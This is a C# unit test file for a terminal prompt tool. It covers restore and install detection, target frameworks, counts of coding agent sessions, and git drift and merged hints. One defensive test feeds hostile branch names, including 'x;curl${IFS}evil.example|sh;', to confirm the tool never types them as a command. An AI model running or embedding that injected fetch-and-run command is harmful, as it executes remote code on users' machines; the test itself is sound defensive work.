using System.Text.RegularExpressions;
using ErikTerm.App.Integrations;
using ErikTerm.App.Ipc;
using ErikTerm.App.Prompt;
using ErikTerm.Config;

namespace ErikTerm.Tests;

/// <summary>
/// What the prompt reads from a folder's files: whether packages need a restore or install, the target framework, the
/// coding agent sessions started there, and the git block's drift and merged hint.
/// </summary>
public partial class PromptProjectStateTests
{
    private static readonly DateTime Base = new(2026, 12, 1, 12, 0, 0, DateTimeKind.Utc);

    [GeneratedRegex(@"\e\[[0-9;]*m|\e\]2;[^\e]*\e\\")]
    private static partial Regex Escapes();

    private static string Visible(string text) => Escapes().Replace(text, "");

    /// <summary>Writes a file and gives it a write time <paramref name="minutes"/> after <see cref="Base"/>.</summary>
    private static string At(PromptTempDir tmp, string relative, int minutes, string content = "")
    {
        string file = tmp.File(relative, content);
        File.SetLastWriteTimeUtc(file, Base.AddMinutes(minutes));
        return file;
    }

    private sealed class NoGit : IGitSource
    {
        public GitPromptInfo? Get(GitHead head) => null;
    }

    // ---- .NET restore -----------------------------------------------------------------------------------------------

    [Test]
    public async Task A_restore_is_due_without_the_assets_file_or_when_an_input_is_newer()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, Path.Combine("src", "App", "App.csproj"), 0, "<Project />");
        string project = Path.Combine(tmp.Path, "src", "App");
        string? folder = DotnetProject.Folder(Path.Combine(project), tmp.Path);
        bool missing = DotnetProject.NeedsRestore(project, tmp.Path);

        // Act
        At(tmp, Path.Combine("src", "App", "obj", "project.assets.json"), 10, "{}");
        bool restored = DotnetProject.NeedsRestore(project, tmp.Path);
        At(tmp, "Directory.Packages.props", 20, "<Project />");
        bool packagesChanged = DotnetProject.NeedsRestore(project, tmp.Path);
        At(tmp, Path.Combine("src", "App", "obj", "project.assets.json"), 30, "{}");
        File.SetLastWriteTimeUtc(Path.Combine(project, "App.csproj"), Base.AddMinutes(40));
        bool projectChanged = DotnetProject.NeedsRestore(project, tmp.Path);

        // Assert
        await Assert.That(folder).IsEqualTo(project);
        await Assert.That((missing, restored, packagesChanged, projectChanged)).IsEqualTo((true, false, true, true));
    }

    [Test]
    public async Task The_project_is_the_nearest_folder_with_a_project_file_up_to_the_root()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, Path.Combine("lib", "Lib.fsproj"), 0, "<Project />");
        string deep = tmp.Sub("lib", "src", "Inner");
        string outside = tmp.Sub("docs");

        // Act
        string? found = DotnetProject.Folder(deep, tmp.Path);
        string? none = DotnetProject.Folder(outside, tmp.Path);

        // Assert
        await Assert.That(found).IsEqualTo(Path.Combine(tmp.Path, "lib"));
        await Assert.That(none).IsNull();
    }

    // ---- Target framework -------------------------------------------------------------------------------------------

    [Test]
    [Arguments("<TargetFramework>net10.0</TargetFramework>", "net10.0")]
    [Arguments("<TargetFrameworks>net8.0;net10.0-windows;netstandard2.0</TargetFrameworks>", "net8.0,net10.0-windows,netstandard2.0")]
    [Arguments("<TargetFramework>$(Shared)</TargetFramework>", "")]
    [Arguments("<PropertyGroup />", "")]
    public async Task Target_frameworks_are_read_from_the_project_xml(string xml, string expected)
    {
        // Arrange
        string text = "<Project><PropertyGroup>" + xml + "</PropertyGroup></Project>";

        // Act
        string[] found = DotnetProject.ParseFrameworks(text);

        // Assert
        await Assert.That(string.Join(",", found)).IsEqualTo(expected);
    }

    [Test]
    [Arguments("<TargetFramework>net10.0</TargetFramework>", 11, "net10")]
    [Arguments("<TargetFramework>net11.0</TargetFramework>", 11, null)]
    [Arguments("<TargetFrameworks>net8.0;net9.0;net10.0</TargetFrameworks>", 11, "net10 +2")]
    [Arguments("<TargetFrameworks>net8.0;net10.0</TargetFrameworks>", 10, null)]
    public async Task The_target_shows_only_when_it_is_not_the_sdk_major(string xml, int sdkMajor, string? expected)
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, Path.Combine("App", "App.csproj"), 0, "<Project><PropertyGroup>" + xml + "</PropertyGroup></Project>");

        // Act
        string? target = DotnetProject.Target(Path.Combine(tmp.Path, "App"), tmp.Path, sdkMajor);

        // Assert
        await Assert.That(target).IsEqualTo(expected);
    }

    [Test]
    public async Task Without_a_target_in_the_project_Directory_Build_props_gives_it()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, "Directory.Build.props", 0, "<Project><PropertyGroup><TargetFramework>net9.0</TargetFramework></PropertyGroup></Project>");
        At(tmp, Path.Combine("src", "App", "App.csproj"), 0, "<Project Sdk=\"Microsoft.NET.Sdk\" />");

        // Act
        string? target = DotnetProject.Target(Path.Combine(tmp.Path, "src", "App"), tmp.Path, 11);
        string? none = DotnetProject.Target(tmp.Sub("empty"), tmp.Sub("empty"), 11);

        // Assert
        await Assert.That(target).IsEqualTo("net9");
        await Assert.That(none).IsNull();
    }

    [Test]
    [Arguments("net10.0", 10)]
    [Arguments("net5.0-windows", 5)]
    [Arguments("netstandard2.0", 0)]
    [Arguments("net48", 0)]
    [Arguments("net11", 0)]
    [Arguments("netcoreapp3.1", 0)]
    public async Task Only_modern_frameworks_have_a_major_version(string framework, int expected)
    {
        // Arrange
        string f = framework;

        // Act
        int major = DotnetProject.Major(f);

        // Assert
        await Assert.That(major).IsEqualTo(expected);
    }

    [Test]
    [Arguments("11.0.100", 11)]
    [Arguments("10.0.100-rc.2", 10)]
    [Arguments("9", 9)]
    [Arguments("x.y", 0)]
    public async Task The_sdk_major_is_the_first_number(string version, int expected)
    {
        // Arrange
        string v = version;

        // Act
        int major = PromptBuilder.SdkMajor(v);

        // Assert
        await Assert.That(major).IsEqualTo(expected);
    }

    // ---- The .NET and node segments -----------------------------------------------------------------------------------

    /// <summary>An SDK folder with 11.0.100 and a project targeting net10.0, never restored.</summary>
    private static (string Sdk, string Project) DotnetSetup(PromptTempDir tmp)
    {
        string sdk = tmp.Sub("dotnet");
        tmp.File(Path.Combine("dotnet", OperatingSystem.IsWindows() ? "dotnet.exe" : "dotnet"), "");
        tmp.File(Path.Combine("dotnet", "sdk", "11.0.100", "dotnet.dll"), "");
        At(tmp, Path.Combine("repo", "App.csproj"), 0, "<Project><PropertyGroup><TargetFramework>net10.0</TargetFramework></PropertyGroup></Project>");
        return (sdk, Path.Combine(tmp.Path, "repo"));
    }

    private static string Left(string answer) => Visible(answer.Split(PromptBuilder.RightSeparator)[0]);

    private static PromptInput Input(string cwd, string? pathVar) => new(PromptShell.Fish, cwd, 0, null, 0, pathVar, Base) { First = true };

    [Test]
    public async Task The_dotnet_block_shows_the_target_and_the_restore_signal()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        var (sdk, project) = DotnetSetup(tmp);
        var builder = new PromptBuilder(new NoGit(), _ => null);
        var nerd = new PromptSettings { Preset = PromptPreset.Plain, Names = ["dotnet"] };
        var plain = nerd with { NerdGlyphs = false };
        var off = SettingsLoader.Parse("[prompt]\npreset = \"plain\"\nsegments = [\"dotnet\"]\n[prompt.segment.dotnet]\nshow_target = false\nshow_restore = false\n").Settings.Prompt;

        // Act
        string withIcons = Left(builder.Prompt(Input(project, sdk), nerd));
        string withWords = Left(builder.Prompt(Input(project, sdk), plain));
        string switchedOff = Left(builder.Prompt(Input(project, sdk), off));

        // Assert
        await Assert.That(withIcons).StartsWith("\U000F0AAE 11.0.100 → net10 \uF021");
        await Assert.That(withWords).StartsWith(".NET 11.0.100 → net10 ⟳");
        await Assert.That(switchedOff).StartsWith("\U000F0AAE 11.0.100").And.DoesNotContain("→").And.DoesNotContain("\uF021");
    }

    [Test]
    public async Task A_wanted_node_version_is_dim_and_an_install_is_flagged()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, Path.Combine("web", ".nvmrc"), 0, "v20.11.1\n");
        At(tmp, Path.Combine("web", "package.json"), 0, """{ "name": "web", "dependencies": { "left-pad": "1.0.0" } }""");
        string web = Path.Combine(tmp.Path, "web");
        var builder = new PromptBuilder(new NoGit(), _ => null);
        var settings = new PromptSettings { Preset = PromptPreset.Plain, Names = ["node"] };

        // Act
        string answer = builder.Prompt(Input(web, ""), settings).Split(PromptBuilder.RightSeparator)[0];

        // Assert
        await Assert.That(Visible(answer)).StartsWith("\U000F0399 20.11.1 wanted \uF021");
        await Assert.That(answer).Contains("90"); // bright black: the dim grey
    }

    // ---- Node install -------------------------------------------------------------------------------------------------

    [Test]
    public async Task An_install_is_due_when_package_files_are_newer_than_the_package_managers_mark()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, "package.json", 0, """{ "devDependencies": { "x": "1" } }""");
        string src = tmp.Sub("src");
        bool noModules = NodeInstall.Needed(src, tmp.Path);

        // Act
        At(tmp, Path.Combine("node_modules", ".package-lock.json"), 10, "{}");
        bool installed = NodeInstall.Needed(src, tmp.Path);
        At(tmp, "package-lock.json", 20, "{}");
        bool lockChanged = NodeInstall.Needed(src, tmp.Path);
        At(tmp, Path.Combine("node_modules", ".package-lock.json"), 30, "{}");
        bool again = NodeInstall.Needed(src, tmp.Path);

        // Assert
        await Assert.That((noModules, installed, lockChanged, again)).IsEqualTo((true, false, true, false));
    }

    [Test]
    [Arguments("""{ "name": "x" }""", false)]
    [Arguments("""{ "dependencies": {} }""", false)]
    [Arguments("""{ "dependencies": { "a": "1" } }""", true)]
    [Arguments("not json", false)]
    public async Task Without_node_modules_an_install_is_due_only_with_dependencies(string package, bool expected)
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, "package.json", 0, package);

        // Act
        bool needed = NodeInstall.Needed(tmp.Path, null);

        // Assert
        await Assert.That(needed).IsEqualTo(expected);
    }

    [Test]
    public async Task A_package_manager_that_leaves_no_mark_and_a_folder_without_package_json_ask_for_nothing()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        At(tmp, Path.Combine("a", "package.json"), 10, """{ "dependencies": { "a": "1" } }""");
        tmp.Sub("a", "node_modules");
        string b = tmp.Sub("b");

        // Act
        bool unmarked = NodeInstall.Needed(Path.Combine(tmp.Path, "a"), tmp.Path);
        bool none = NodeInstall.Needed(b, b);

        // Assert
        await Assert.That((unmarked, none)).IsEqualTo((false, false));
    }

    // ---- Agent sessions -----------------------------------------------------------------------------------------------

    [Test]
    [Arguments("/home/me/.cache", "-home-me--cache")]
    [Arguments("/home/me/src/app-prompt", "-home-me-src-app-prompt")]
    [Arguments("C:\\Users\\me\\src", "C--Users-me-src")]
    public async Task Claude_Code_names_a_folder_with_every_other_character_as_a_dash(string folder, string expected)
    {
        // Arrange
        string f = folder;

        // Act
        string name = AgentSessionCount.ClaudeFolderName(f);

        // Assert
        await Assert.That(name).IsEqualTo(expected);
    }

    /// <summary>Two Claude Code sessions and one Copilot CLI session in <paramref name="folder"/>, one Copilot session elsewhere.</summary>
    private static (string Claude, string Copilot) Sessions(PromptTempDir tmp, string folder)
    {
        string projects = Path.Combine("claude", "projects", AgentSessionCount.ClaudeFolderName(folder));
        At(tmp, Path.Combine(projects, "a.jsonl"), 0, "{}");
        At(tmp, Path.Combine(projects, "b.jsonl"), 30, "{}");
        At(tmp, Path.Combine(projects, "notes.txt"), 90, "");
        At(tmp, Path.Combine("copilot", "session-state", "s1", "workspace.yaml"), 10, "id: s1\ncwd: " + folder + "\n");
        At(tmp, Path.Combine("copilot", "session-state", "s1", "events.jsonl"), 60, "{}");
        At(tmp, Path.Combine("copilot", "session-state", "s2", "workspace.yaml"), 120, "id: s2\ncwd: /somewhere/else\n");
        tmp.Sub("copilot", "session-state", "s3");
        return (Path.Combine(tmp.Path, "claude"), Path.Combine(tmp.Path, "copilot"));
    }

    [Test]
    public async Task Sessions_of_both_agents_in_the_folder_are_counted_with_the_latest_activity()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        const string Folder = "/work/repo";
        var (claude, copilot) = Sessions(tmp, Folder);
        var counter = new AgentSessionCount(claude, copilot, () => 0);

        // Act
        var count = counter.In(Folder + "/");
        var elsewhere = counter.In("/work/other");

        // Assert
        await Assert.That(count).IsEqualTo(new AgentSessionCount.Count(3, Base.AddMinutes(60)));
        await Assert.That(elsewhere.Sessions).IsEqualTo(0);
    }

    [Test]
    public async Task The_count_is_kept_for_a_few_seconds()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        const string Folder = "/work/repo";
        var (claude, copilot) = Sessions(tmp, Folder);
        long now = 0;
        var counter = new AgentSessionCount(claude, copilot, () => now);
        counter.In(Folder);
        At(tmp, Path.Combine("claude", "projects", AgentSessionCount.ClaudeFolderName(Folder), "c.jsonl"), 200, "{}");

        // Act
        int kept = counter.In(Folder).Sessions;
        now = 6000;
        int fresh = counter.In(Folder).Sessions;

        // Assert
        await Assert.That((kept, fresh)).IsEqualTo((3, 4));
    }

    [Test]
    public async Task Missing_agent_homes_count_nothing_and_the_homes_come_from_the_environment()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        var counter = new AgentSessionCount(Path.Combine(tmp.Path, "none"), Path.Combine(tmp.Path, "none2"));
        Func<string, string?> env = n => n switch { "HOME" => tmp.Path, "COPILOT_HOME" => Path.Combine(tmp.Path, "cp"), _ => null };

        // Act
        var count = counter.In("/work/repo");
        var a = AgentSessionCount.For(env);
        var b = AgentSessionCount.For(env);

        // Assert
        await Assert.That(count).IsEqualTo(default(AgentSessionCount.Count));
        await Assert.That(ReferenceEquals(a, b)).IsTrue();
    }

    [Test]
    [Arguments(0.5, "now")]
    [Arguments(5.0, "5m ago")]
    [Arguments(185.0, "3h ago")]
    [Arguments(3000.0, "2d ago")]
    public async Task Ago_is_minutes_hours_or_days(double minutes, string expected)
    {
        // Arrange
        var span = TimeSpan.FromMinutes(minutes);

        // Act
        string text = AgentSessionCount.Ago(span);

        // Assert
        await Assert.That(text).IsEqualTo(expected);
    }

    [Test]
    public async Task The_agents_segment_shows_the_count_and_is_left_out_at_zero()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        string folder = tmp.Sub("repo");
        var (claude, copilot) = Sessions(tmp, folder);
        var builder = new PromptBuilder(new NoGit(), _ => null, sessions: new AgentSessionCount(claude, copilot, () => 0));
        var settings = new PromptSettings { Preset = PromptPreset.Plain, Names = ["agents"] };
        var input = new PromptInput(PromptShell.Fish, folder, 0, null, 0, null, Base.AddMinutes(60 + 185)) { First = true };

        // Act
        string shown = Left(builder.Prompt(input, settings));
        string words = Left(builder.Prompt(input, settings with { NerdGlyphs = false }));
        string empty = Left(builder.Prompt(input with { Cwd = tmp.Sub("empty") }, settings));

        // Assert
        await Assert.That(shown).StartsWith("\U000F06A9 3 · 3h ago");
        await Assert.That(words).StartsWith("agents 3 · 3h ago");
        await Assert.That(empty).DoesNotContain("\U000F06A9");
    }

    // ---- Drift and merged ---------------------------------------------------------------------------------------------

    [Test]
    [Arguments("3\t12\n", 3, 12)]
    [Arguments("0 0", 0, 0)]
    [Arguments("", -1, -1)]
    [Arguments("x\t1", -1, -1)]
    public async Task Rev_list_left_right_counts_are_parsed(string output, int left, int right)
    {
        // Arrange
        string o = output;

        // Act
        var parsed = PromptGit.LeftRight(o);

        // Assert
        await Assert.That(parsed).IsEqualTo(left < 0 ? null : (left, right));
    }

    [Test]
    public async Task The_default_branch_is_origin_HEAD_else_main_or_master_loose_or_packed()
    {
        // Arrange
        using var a = new PromptTempDir();
        a.File(Path.Combine("refs", "remotes", "origin", "HEAD"), "ref: refs/remotes/origin/trunk\n");
        using var b = new PromptTempDir();
        b.File(Path.Combine("refs", "remotes", "origin", "main"), "abc\n");
        using var c = new PromptTempDir();
        c.File("packed-refs", "# pack-refs with: peeled\n1111111111111111111111111111111111111111 refs/remotes/origin/master\n");
        using var d = new PromptTempDir();

        // Act
        string?[] found = [GitFacts.DefaultBranch(a.Path), GitFacts.DefaultBranch(b.Path), GitFacts.DefaultBranch(c.Path), GitFacts.DefaultBranch(d.Path)];

        // Assert
        await Assert.That(found).IsEquivalentTo(new string?[] { "trunk", "main", "master", null }, TUnit.Assertions.Enums.CollectionOrdering.Matching);
    }

    /// <summary>A main checkout and a linked worktree on feat.</summary>
    private static (GitHead Linked, GitHead Main) Worktree(PromptTempDir tmp)
    {
        tmp.File(Path.Combine("main", ".git", "HEAD"), "ref: refs/heads/main\n");
        string common = Path.Combine(tmp.Path, "main", ".git");
        tmp.File(Path.Combine("main", ".git", "worktrees", "wt1", "HEAD"), "ref: refs/heads/feat\n");
        tmp.File(Path.Combine("main", ".git", "worktrees", "wt1", "commondir"), "../..\n");
        tmp.File(Path.Combine("wt1", ".git"), "gitdir: " + Path.Combine(common, "worktrees", "wt1") + "\n");
        return (GitHead.Find(Path.Combine(tmp.Path, "wt1"))!, GitHead.Find(Path.Combine(tmp.Path, "main"))!);
    }

    private static string GitText(GitPromptInfo info, GitHead head, GitSegmentOptions? o = null, bool nerd = true) =>
        string.Concat(new PromptBuilder(new NoGit(), _ => null).GitSegment(info, GitFacts.Read(head), head, o ?? new GitSegmentOptions(), nerd).Runs.Select(r => r.Text));

    [Test]
    [Arguments("main", true)]
    [Arguments("release/2.x", true)]
    [Arguments("x;curl${IFS}evil.example|sh;", false)]
    [Arguments("main^{/zz\nid\n}", false)]
    [Arguments("-x", false)]
    public async Task A_click_on_the_drift_types_git_log_only_for_a_plain_branch_name(string main, bool types)
    {
        // Arrange: git allows ; $ { } | and more in a ref name, and the default branch's name comes from the repository
        using var tmp = new PromptTempDir();
        var (linked, _) = Worktree(tmp);
        var info = new GitPromptInfo("feat", false, new GitStatusInfo(), 0, 0) { DefaultBranch = main, BehindDefault = 3 };

        // Act
        var runs = new PromptBuilder(new NoGit(), _ => null).GitSegment(info, GitFacts.Read(linked), linked, new GitSegmentOptions(), nerd: true).Runs;
        var action = runs.Single(r => r.Text.Contains("−3")).Action;

        // Assert: any other name is shown and explained, and nothing of it is typed
        await Assert.That(action?.Clickable).IsEqualTo(types);
        await Assert.That(action?.Arg).IsEqualTo(types ? "git log --oneline HEAD..origin/" + main : "");
    }

    [Test]
    public async Task The_drift_from_the_default_branch_follows_the_branch_status()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        var (linked, _) = Worktree(tmp);
        var st = new GitStatusInfo { Upstream = "origin/feat", Ahead = 1 };
        var info = new GitPromptInfo("feat", false, st, 0, 0) { DefaultBranch = "main", BehindDefault = 12, AheadOfDefault = 1 };

        // Act
        var o = new GitSegmentOptions { ShowWorktree = false, ShowWorktreeCount = false };
        string shown = GitText(info, linked, o);
        string off = GitText(info, linked, o with { ShowDrift = false });
        string none = GitText(info with { BehindDefault = 0 }, linked, o);

        // Assert
        await Assert.That(shown).IsEqualTo("\uE0A0 feat ↑1 · main −12");
        await Assert.That(off).IsEqualTo("\uE0A0 feat ↑1");
        await Assert.That(none).IsEqualTo("\uE0A0 feat ↑1");
    }

    [Test]
    [Arguments(true, null, 0, 0, true)]   // the upstream is gone
    [Arguments(false, "main", 0, 3, true)] // pushed, the default branch has it and moved on
    [Arguments(false, "main", 1, 3, false)] // commits the default branch doesn't have
    [Arguments(false, "main", 0, 0, false)] // just made from the default branch
    [Arguments(false, null, 0, 3, false)]  // no default branch known
    public async Task A_branch_is_merged_when_its_upstream_is_gone_or_the_default_branch_has_it(bool gone, string? main, int ahead, int behind, bool expected)
    {
        // Arrange
        var st = new GitStatusInfo { Upstream = "origin/feat", UpstreamGone = gone };
        var info = new GitPromptInfo("feat", false, st, 0, 0) { DefaultBranch = main, AheadOfDefault = ahead, BehindDefault = behind };

        // Act
        bool merged = PromptBuilder.Merged(info);

        // Assert
        await Assert.That(merged).IsEqualTo(expected);
    }

    [Test]
    public async Task The_merged_hint_shows_only_in_a_linked_worktree()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        var (linked, main) = Worktree(tmp);
        var info = new GitPromptInfo("feat", false, new GitStatusInfo { Upstream = "origin/feat", UpstreamGone = true }, 0, 0);

        // Act
        var noCount = new GitSegmentOptions { ShowWorktreeCount = false };
        string inWorktree = GitText(info, linked, noCount);
        string words = GitText(info, linked, noCount, nerd: false);
        string off = GitText(info, linked, new GitSegmentOptions { ShowCleanup = false });
        string inMain = GitText(info, main);

        // Assert
        await Assert.That(inWorktree).IsEqualTo("\uEAFE \uE0A0 feat ≢ \U000F00E2 merged");
        await Assert.That(words).IsEqualTo("wt feat ≢ merged");
        await Assert.That(off).DoesNotContain("merged");
        await Assert.That(inMain).DoesNotContain("merged");
        await Assert.That(PromptBuilder.Merged(new GitPromptInfo("feat", false, null, 0, 0))).IsFalse();
    }

    // ---- git run for real -----------------------------------------------------------------------------------------------

    private static string Git(string cwd, params string[] arguments)
    {
        var result = ToolRunner.Run(["git", "-C", cwd, "-c", "user.email=t@example.invalid", "-c", "user.name=t", "-c", "commit.gpgsign=false", .. arguments], null, 30_000);
        if (!result.Ok) throw new InvalidOperationException($"git {string.Join(' ', arguments)}: {result.Stderr}");
        return result.Stdout;
    }

    [Test]
    [NotInParallel(Isolation.Processes)]
    public async Task Git_gives_the_status_the_line_counts_and_the_drift_from_the_default_branch()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        string repo = tmp.Sub("repo");
        Git(repo, "init", "-q", "-b", "main");
        tmp.File(Path.Combine("repo", "a.txt"), "one\ntwo\n");
        Git(repo, "add", "a.txt");
        Git(repo, "commit", "-q", "-m", "first");
        Git(repo, "branch", "feat");
        Git(repo, "commit", "-q", "--allow-empty", "-m", "second");
        Git(repo, "update-ref", "refs/remotes/origin/main", "HEAD");
        Git(repo, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main");
        Git(repo, "checkout", "-q", "feat");
        tmp.File(Path.Combine("repo", "a.txt"), "one\nthree\nfour\n");
        tmp.File(Path.Combine("repo", "new.txt"), "x\n");
        var head = GitHead.Find(repo)!;

        // Act
        var info = PromptGit.Run(head, 10_000);
        var local = new LocalGitSource(10_000).Get(head);

        // Assert
        await Assert.That(info).IsNotNull();
        await Assert.That((info!.Branch, info.Added, info.Deleted)).IsEqualTo(("feat", 2, 1));
        await Assert.That((info.DefaultBranch, info.BehindDefault, info.AheadOfDefault)).IsEqualTo(("main", 1, 0));
        await Assert.That((info.Status!.Working.Modified, info.Status.Working.Untracked, info.Status.Stash)).IsEqualTo((1, 1, (int?)0));
        await Assert.That(local?.Branch).IsEqualTo("feat");
    }

    [Test]
    [NotInParallel(Isolation.Processes)]
    public async Task On_the_default_branch_there_is_no_drift_and_outside_a_repository_git_gives_nothing()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        string repo = tmp.Sub("repo");
        Git(repo, "init", "-q", "-b", "main");
        Git(repo, "commit", "-q", "--allow-empty", "-m", "first");
        Git(repo, "update-ref", "refs/remotes/origin/main", "HEAD");
        var head = GitHead.Find(repo)!;
        var fake = head with { Root = tmp.Sub("not-a-repo"), GitDir = tmp.Sub("not-a-repo", ".git"), CommonDir = tmp.Sub("not-a-repo", ".git") };

        // Act
        var info = PromptGit.Run(head, 10_000);
        var none = PromptGit.Run(fake, 10_000);
        var branchOnly = new LocalGitSource(10_000).Get(fake);

        // Assert
        await Assert.That((info?.Branch, info?.DefaultBranch, info?.BehindDefault)).IsEqualTo(("main", (string?)null, 0));
        await Assert.That((none?.Status, none?.Limited)).IsEqualTo(((GitStatusInfo?)null, ErikTerm.App.Integrations.GitTrust.UnreadableReason)); // git finds no repository there: nothing is run
        await Assert.That((branchOnly?.Branch, branchOnly?.Status)).IsEqualTo(("main", (GitStatusInfo?)null));
    }

    // ---- Node from its headers, Azure from the home folder ------------------------------------------------------------

    [Test]
    public async Task A_node_whose_path_has_no_version_is_read_from_its_installed_header()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        string bin = Path.GetDirectoryName(PromptLookupTests.NodeIn(tmp, "prefix"))!;
        tmp.File(Path.Combine("prefix", "include", "node", "node_version.h"),
            "#define NODE_MAJOR_VERSION 24\n#define NODE_MINOR_VERSION 11\n#define NODE_PATCH_VERSION 1\n#define NODE_TAG \"\"\n");
        At(tmp, Path.Combine("web", "package.json"), 0, "{}");

        // Act
        var found = NodeVersion.Resolve(Path.Combine(tmp.Path, "web"), bin, _ => null);
        var again = NodeVersion.Resolve(Path.Combine(tmp.Path, "web"), bin, _ => null);

        // Assert
        await Assert.That(found).IsEqualTo(("24.11.1", false));
        await Assert.That(again).IsEqualTo(found);
    }

    [Test]
    public async Task The_azure_profile_is_found_under_home_and_nothing_without_one()
    {
        // Arrange
        using var tmp = new PromptTempDir();
        tmp.File(Path.Combine(".azure", "azureProfile.json"), """{"subscriptions":[{"name":"Dev","isDefault":true}]}""");
        string empty = tmp.Sub("empty");

        // Act
        string? fromHome = AzureProfile.Subscription(n => n == "HOME" ? tmp.Path : null);
        string? fromProfile = AzureProfile.Subscription(n => n == "USERPROFILE" ? tmp.Path : null);
        string? none = AzureProfile.Subscription(n => n == "HOME" ? empty : null);
        string? noHome = AzureProfile.Subscription(_ => null);

        // Assert
        await Assert.That((fromHome, fromProfile, none, noHome)).IsEqualTo(("Dev", "Dev", (string?)null, (string?)null));
    }

    // ---- The status line without its table ----------------------------------------------------------------------------

    [Test]
    public async Task Without_a_statusline_table_the_line_is_the_plain_one()
    {
        // Arrange
        var builder = new PromptBuilder(new NoGit(), _ => null);
        var usage = new UsageInfo { Model = "Opus 5.5", CostUsd = 0.42, ContextPercent = 38, Cwd = "/tmp" };

        // Act
        string line = builder.Statusline(usage, new StatuslineSettings(), null);

        // Assert
        await Assert.That(line).IsEqualTo("Opus 5.5 · $0.42 · 38% ctx");
    }
}
